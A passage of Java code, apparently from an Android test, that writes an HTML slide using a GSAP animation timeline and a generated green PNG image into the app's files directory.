                + "const tl = gsap.timeline({ paused: true });tl.to('#label', { x: 20, duration: 1 });"
                + "Faditor.register(tl, 1000);</script></body></html>";
    }

    private File write(String name, String html) throws Exception {
        File d = new File(app.getFilesDir(), "outside-" + name + "/slides");   // as in a project
        d.mkdirs();
        try (FileOutputStream o = new FileOutputStream(new File(d, "mine.png"))) { o.write(png(Color.GREEN)); }
        File f = new File(d, "slide.html");
        put(f, html);
        return f;
    }

    private static byte[] png(int colour) {
        Bitmap b = Bitmap.createBitmap(64, 64, Bitmap.Config.ARGB_8888);
        new Canvas(b).drawColor(colour);
        ByteArrayOutputStream o = new ByteArrayOutputStream();
        b.compress(Bitmap.CompressFormat.PNG, 100, o);
        return o.toByteArray();
    }
}
